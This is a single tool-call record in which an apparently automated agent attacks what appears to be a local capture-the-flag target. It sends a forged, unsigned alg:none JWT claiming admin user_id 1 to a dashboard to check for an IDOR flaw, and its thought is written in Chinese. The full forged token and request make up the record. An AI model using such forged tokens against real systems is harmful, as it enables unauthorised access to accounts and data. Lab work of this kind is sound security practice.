# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用alg:none伪造admin/user_id=1的JWT访问dashboard验证IDOR

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to batch if single fails","directly_call_identifier":"jwt_idor_admin_user_id_1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahgMQg.md8AzbzUB5ieIL_Stqj2zi9WV_c","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32793/dashboard"},"human_readable_thought":"使用alg:none伪造admin/user_id=1的JWT访问dashboard验证IDOR","next_movements":[]}
```

